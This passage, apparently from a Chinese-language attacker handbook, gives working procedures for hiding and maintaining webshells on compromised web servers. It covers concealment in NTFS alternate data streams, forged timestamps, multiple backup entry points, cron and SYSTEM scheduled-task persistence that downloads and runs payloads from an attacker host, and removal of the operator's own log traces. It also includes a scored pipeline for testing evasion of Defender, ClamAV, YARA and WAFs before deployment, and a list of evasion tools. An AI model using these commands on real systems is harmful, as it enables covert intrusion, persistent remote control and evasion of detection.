Set-Content -Path "[WEBROOT]\web.config" -Stream "x" -Value (Get-Content .\shell.aspx -Raw)   # ADS
dir /r "[WEBROOT]\web.config"                              # 查询流名
```
```bash
# [TGT] 三层维持一次做完：时间戳 / 点前缀 / 双写（业务名 + 隐藏名）
for f in [WEBROOT]/img/.cache.php [WEBROOT]/includes/.tpl_9c1e.php; do
  install -m 0644 shell.php "$f"; touch -r [WEBROOT]/index.php "$f"
done
touch -r [WEBROOT]/img/ [WEBROOT]/img/                       # 目录 mtime 也要对齐
touch -r [WEBROOT]/includes/ [WEBROOT]/includes/
ls -la --time-style=full-iso [WEBROOT]/img/ [WEBROOT]/includes/
# 自查暴露面：按 mtime 倒序前 10，理想情况自己的马不在里面
find [WEBROOT] -type f -printf '%T@ %p\n' 2>/dev/null | sort -rn | head -10
```
```powershell
# [TGT] Windows：ADS + 只改已有文件，不动目录结构
$c = Get-Content .\shell.aspx -Raw
Set-Content -Path "[WEBROOT]\web.config" -Stream "x" -Value $c
Get-Item "[WEBROOT]\web.config" -Stream * | Select-Object Stream,Length
attrib +h +s "[WEBROOT]\web.config"; Get-ChildItem -Force "[WEBROOT]" | Select-Object Name,Attributes
```

判据：`ls -la --time-style=full-iso` 与邻居一致；`find [WEBROOT] -newer [WEBROOT]/index.php` 不出现在结果里。
### 34. 多入口冗余
主 `[WEBROOT]/upload/2024/03/logo_7f2a.php`（参数 `3f9a1c`）、备 `[WEBROOT]/cache/.tpl/9c1e.phtml`（参数 `e2b7d0`）、备2 无文件（`.user.ini` → 图片马）。命名规则：主入口贴业务路径带日期，备份入口点前缀短名；参数名与口令每个入口独立。判据：两条 `curl` 都回显，杀软清掉一个后 5 分钟内另一个仍在。
```bash
# [ATT] 三入口健康检查（每 10 分钟一轮，任一活着就继续）
cat > ~/ops/entries.txt <<'EOF'
http://[TGT]/upload/2024/03/logo_7f2a.php|3f9a1c
http://[TGT]/cache/.tpl/9c1e.phtml|e2b7d0
http://[TGT]/upload/logo.jpg|.user.ini
EOF
while IFS='|' read -r u p; do
  c=$(curl -s -o /dev/null -m 8 -w '%{http_code}' -d "$p=$(printf id | base64 -w0)" "$u")
  printf '%-5s %-62s %s\n' "$c" "$u" "$([ "$c" = 200 ] && echo ALIVE || echo DEAD)"
done < ~/ops/entries.txt
```
```bash
# [TGT] 一入口被删，从另一入口原地恢复（不用重新上传）
cp [WEBROOT]/cache/.tpl/9c1e.phtml [WEBROOT]/upload/2024/03/logo_7f2a.php
touch -r [WEBROOT]/index.php [WEBROOT]/upload/2024/03/logo_7f2a.php
ls -la [WEBROOT]/upload/2024/03/ [WEBROOT]/cache/.tpl/
md5sum [WEBROOT]/cache/.tpl/9c1e.phtml [WEBROOT]/upload/2024/03/logo_7f2a.php
```

### 35. 自动重连机制
```bash
*/7 * * * * curl -s -m 5 http://[ATT]/s.b64 -o /var/www/html/cache/.9c1e.php && touch -r /var/www/html/index.php /var/www/html/cache/.9c1e.php
```
```ini
# ~/.config/systemd/user/cache-sync.{service,timer}：不写 cron 日志
[Timer]
OnBootSec=3min
OnUnitActiveSec=7min
```
```powershell
schtasks /create /tn "CacheSync" /tr "powershell -w hidden -c iwr http://[ATT]/s.ps1|iex" /sc minute /mo 9 /ru SYSTEM
```
判据：手动删马后等一个周期 `ls` 回来；`crontab -l`、`systemctl --user list-timers`、`schtasks /query` 三处有对应项。写入前先看这三处有没有别人的马，别把自己的持久化条目露在别人的旁边。
### 36. 清理：什么时候该删、怎么删干净
该删的时点：目标进应急响应（文件被反复删即有人在看）、要交报告、要换成内存马。
```bash
rm -f [WEBROOT]/upload/2024/03/logo_7f2a.php [WEBROOT]/cache/.tpl/9c1e.phtml [WEBROOT]/upload/.user.ini
php -r 'if (function_exists("opcache_reset")) opcache_reset();'     # 缓存里的旧马失效
crontab -l | grep -v 's.b64' | crontab -; systemctl --user disable --now cache-sync.timer
schtasks /delete /tn "CacheSync" /f
grep -n 'logo_7f2a' /var/log/nginx/access.log                        # 清自己那次访问，清法见 anti-forensics 卡
```
```bash
# [TGT] 删前先列清单（防止删了主入口忘了备份入口）
find [WEBROOT] -type f \( -name '*7f2a*' -o -name '.user.ini' -o -name '9c1e*' \) -printf '%T@ %s %p\n' | sort -rn
# 全量删 + 刷 opcache
find [WEBROOT] -type f \( -name '*7f2a*' -o -name '.user.ini' -o -name '9c1e*' \) -delete
php -r 'function_exists("opcache_reset") && opcache_reset();'
grep -rn 'logo_7f2a\|9c1e' /etc/nginx /etc/apache2 /etc/php 2>/dev/null | head
# 持久化四层全清（cron / systemd user / FPM 配置 / shell rc）
crontab -l 2>/dev/null | grep -v 's\.b64\|cache-sync' | crontab - 2>/dev/null
systemctl --user disable --now cache-sync.timer 2>/dev/null; rm -f ~/.config/systemd/user/cache-sync.*
sed -i '/auto_prepend_file/d' /etc/php/*/fpm/pool.d/*.conf 2>/dev/null
grep -rn 's\.b64\|cache-sync' ~/.bashrc ~/.profile /etc/rc.local 2>/dev/null
```
```powershell
schtasks /query /tn "CacheSync" /fo LIST; schtasks /delete /tn "CacheSync" /f
Get-Content "[WEBROOT]\web.config" -Stream x -EA 0 | Measure-Object -Character
Remove-Item "[WEBROOT]\web.config" -Stream x -EA 0
```

判据：`find [WEBROOT] -name '*7f2a*' -o -name '.user.ini'` 为空；两条入口都 404；`opcache_get_status()` 无对应脚本。`rm` 后 3 秒重现 → 定时任务没找完；`opcache_reset` 后仍能访问 → 有内存马或 FPM 的 `auto_prepend_file` 残留。

## 八、自测与判据
```bash
# [ATT] 自测流水线：静态 → 语义 → 动态 → 流量，四关顺序不能反
mkdir -p /tmp/samples; cp s*.php /tmp/samples/ 2>/dev/null; ls /tmp/samples
yara -r rules/ /tmp/samples/; clamscan -r --detect-php=yes -q /tmp/samples/; echo "clamscan rc=$?"
curl -s -o /dev/null -w 'upload=%{http_code}\n' -F 'file=@/tmp/samples/s1.php' "http://[TGT]/upload.php"
# 第四关：语义层（雷池/云盾）只有在真实上传点才能验，本地引擎测不出来
curl -s -o /dev/null -w 'semantic=%{http_code}\n' -F 'file=@/tmp/samples/s1.php' "http://[TGT]/upload.php"
curl -s -d 'q=id' "http://[TGT]/upload/s1.php" | grep -c 'uid='; echo
curl -s -d 'q=id' "http://[TGT]/upload/s1.php" | head -c 120; echo
```

### 37. 本地杀软自测
```powershell
& "C:\Program Files\Windows Defender\MpCmdRun.exe" -Scan -ScanType 3 -File "C:\tmp\s1.php" -DisableRemediation
Get-MpThreatDetection | Select-Object -Last 5      # 检出名 + Resources 字段给文件偏移
```
```bash
clamscan -r --detect-php=yes --max-filesize=5M /tmp/samples/
yara -r rules/webshell_index.yar /tmp/samples/
```
```powershell
# Defender：三档扫描 + 检出名反查特征
Update-MpSignature; Get-MpComputerStatus | Select-Object AntivirusSignatureVersion
MpCmdRun.exe -Scan -ScanType 3 -File "C:\tmp\s1.php" -DisableRemediation
Get-MpThreatDetection | Sort-Object InitialDetectionTime -Descending | Select-Object -First 3 ThreatID,Resources
```
```bash
# ClamAV：正则引擎能看 PHP 语法，比特征库更容易抓「刚写的马」
freshclam --quiet; clamscan --version | head -1
clamscan -d /var/lib/clamav --detect-php=yes --heuristic-alerts=yes -r /tmp/samples/
# YARA：自写规则 + 公开规则集叠加，输出「样本 → 命中规则名」
yara -r -w rules/ /tmp/samples/; yara -r -w /opt/yara-rules/index.yar /tmp/samples/
for f in /tmp/samples/*.php; do
  printf '%-26s %s\n' "$(basename "$f")" "$(yara -r rules/*.yar "$f" 2>/dev/null | cut -d' ' -f1 | tr '\n' ',')"
done
```

火绒：个人版无公开扫描 CLI，用「火绒剑」`HRSword.exe` 的行为监控 + 右键扫描；企业版控制台下发查杀任务，接口形如 `curl -k -X POST "https://[HR_CONSOLE]/api/[VER]/scan/task" -H "Authorization: [TOKEN]" -d '{"path":"C:\\tmp"}'`（以控制台抓包为准）。判据：`No threats found` = 静态过；报出名字就拿检出名反查特征。
### 38. 在线多引擎（VirusTotal）
先查哈希，不上传样本：
```bash
sha256sum s1.php
curl -s --url "https://www.virustotal.com/api/v3/files/$(sha256sum s1.php | cut -d' ' -f1)" \
     -H "x-apikey: $VT_KEY" | jq '.data.attributes.last_analysis_stats'
```
确认是无命令执行的 stub 才上传：
```bash
curl -s -X POST --url https://www.virustotal.com/api/v3/files -H "x-apikey: $VT_KEY" \
     --form file=@stub.php | jq -r '.data.id' | tee /tmp/vt_id
curl -s --url "https://www.virustotal.com/api/v3/analyses/$(cat /tmp/vt_id)" \
     -H "x-apikey: $VT_KEY" | jq '.data.attributes.stats'
```
免费 key 限 4 次/分钟、500 次/天；`malicious` 门限设 0（1-2 家误报是常态）。有回连逻辑的样本别上传：VT 沙箱会真执行，C2 域名会进公开情报。
### 39. 判据表：静态过 / 动态过 / 流量过
| 项 | 通过标准 | 验证 | 不通过的表现 |
|---|---|---|---|
| 静态过 | Defender + ClamAV + YARA 三套 0 命中 | §37 三条命令 | 任一报 webshell/PHP.Backdoor |
| 语义过 | 雷池/云盾上传不告警 | 测试 WAF 后台上传 | 告警"PHP 一句话木马" |
| 动态过 | 发命令有正确回显 | `curl -d 'q=id'` 回 `uid=0` | 403 / 空白 / 回显被替换 |
| 流量过 | IDS/NDR 无告警，抓包无固定特征 | `tcpdump` 自查 §23/§24 | 命中冰蝎 Accept / 哥斯拉 16 字符前缀 |
| 长度过 | 同命令两次密文与长度都不同 | 连发两次对比 | 密文相同=ECB；长度相同=固定 padding |

```bash
# [ATT] 五项判定自动化（对应上表 5 行，输出 PASS/FAIL + 打分）
S="http://[TGT]"; P="/upload/x.php"; pass=0
chk(){ printf '%-12s %s\n' "$1" "$2"; [ "$2" = "$3" ] && pass=$((pass+1)); }
chk 静态-可达 "$(curl -s -o /dev/null -m 8 -w '%{http_code}' "$S$P")" 200
chk 静态-查杀 "$(clamscan -q --detect-php=yes "$P" >/dev/null 2>&1; echo $?)" 0
chk 动态-回显 "$(curl -s -d 'q=id' "$S$P" | grep -c 'uid=')" 1
l1=$(curl -s -d 'q=id' "$S$P" | md5sum | cut -d' ' -f1)
l2=$(curl -s -d 'q=id' "$S$P" | md5sum | cut -d' ' -f1)
chk 长度-随机 "$([ "$l1" = "$l2" ] && echo 0 || echo 1)" 1
tcpdump -i [IFACE] -A -s0 -c 5 "tcp port 80 and host [TGT]" > /tmp/c.txt 2>/dev/null
chk 流量-特征 "$(grep -c 'q=\.2' /tmp/c.txt)" 0
printf 'PASS %d/5 -> %s\n' "$pass" "$([ "$pass" -eq 5 ] && echo 可投放 || echo 降级或重写)"
```

打分：三项全过 = 可投放；静态过+动态过 = 只在内网用；动态过但流量不过 = 换协议（§25）；静态不过 = 重写。

## 九、工具清单
```bash
# [ATT] 一键装齐（git + go 环境；jar 类工具直接拉 release）
mkdir -p ~/tools && cd ~/tools
git clone --depth 1 https://github.com/rebeyond/Behinder 2>/dev/null
git clone --depth 1 https://github.com/BeichenDream/Godzilla 2>/dev/null
git clone --depth 1 https://github.com/yzddMr6/webshell-venom 2>/dev/null
git clone --depth 1 https://github.com/LandGrey/webshell-detect-bypass 2>/dev/null
ls -d ~/tools/*/ | wc -l; du -sh ~/tools
```

| 名称 | GitHub | 用途 |
|---|---|---|
| 冰蝎 Behinder | `rebeyond/Behinder` | Java/PHP/C# 加密 webshell 客户端，4.x 支持自定义 key 与请求头 |
| 哥斯拉 Godzilla | `BeichenDream/Godzilla` | AES/XOR 多协议管理器，含 memshell 插件 |
| 蚁剑 AntSword | `AntSwordProject/antSword` | PHP/ASP/JSP 管理，插件体系（含免杀插件 `as_webshell_venom`） |
| AntSword-Loader | `AntSwordProject/AntSword-Loader` | 源码加载器，改默认 UA 与参数名用 |
| webshell-venom | `yzddMr6/webshell-venom` | PHP 免杀生成器：垃圾代码填充 + 变形，批量出样本 |
| webshell-detect-bypass | `LandGrey/webshell-detect-bypass` | 免杀技巧集合 + 各引擎绕过实测，写自定义马前先读 |
| tennc/webshell | `tennc/webshell` | 语法变体样本库，逆向规则集的对照集 |
| Weevely3 | `epinna/weevely3` | PHP 马生成 + 自带混淆通信，命令行交互 |
| SharPyShell | `antonioCoco/SharPyShell` | .NET/ASPX 加密马，AES+压缩，绕 aspx 明文特征 |
| java-memshell-generator | `pen4uin/java-memshell-generator` | Java 内存马一键生成（Filter/Servlet/Interceptor/Agent） |
| AttackWebFrameworkTools | `Anonymous-ghost/AttackWebFrameworkTools` | 各框架内存马与利用链，含哥斯拉协议参考实现 |

## 附：一页流程
```bash
# [ATT] 一页流程的可执行版：按顺序跑，每步失败即停
V=$(php -v | head -1); echo "① 定版本 $V"
cp s1.php /tmp/samples/ && php -l /tmp/samples/s1.php && echo "② 出变体 OK"
clamscan -q --detect-php=yes /tmp/samples/s1.php; yara -r rules/ /tmp/samples/s1.php; echo "③ 静态过"
curl -s -o /dev/null -m 8 -w '④ 上传 %{http_code}\n' -F 'file=@/tmp/samples/s1.php' "http://[TGT]/upload.php"
curl -s -d 'q=id' "http://[TGT]/upload/s1.php" | head -c 80; echo " <- ⑤ 动态"
tcpdump -i [IFACE] -A -s0 -c 10 'tcp port 80' > /tmp/f.txt 2>/dev/null; grep -c 'q=\.2' /tmp/f.txt; echo "⑥ 流量"
touch -r [WEBROOT]/index.php [WEBROOT]/upload/s1.php; echo "⑦ 稳定化完成"
```

`① 定版本` php -v / java -version / .NET 版本 → 决定哪套语法；`② 出三变体` 静态（拼接/回调）、编码（三层解码）、流量（自写协议）；`③ 过静态` MpCmdRun -ScanType 3 -File + ClamAV + YARA；`④ 上传判定` 403/404/500/消失 → 查 §1.5；`⑤ 动态验证` curl 发命令看回显是否明文、是否被过滤；`⑥ 流量改造` 改 key/模式/padding 并抓包自查 §23/§24；`⑦ 稳定化` `touch -r` + 双入口 + 定时回写；`⑧ 降级` 内存马见 memory-shell，落地马留作跳板。
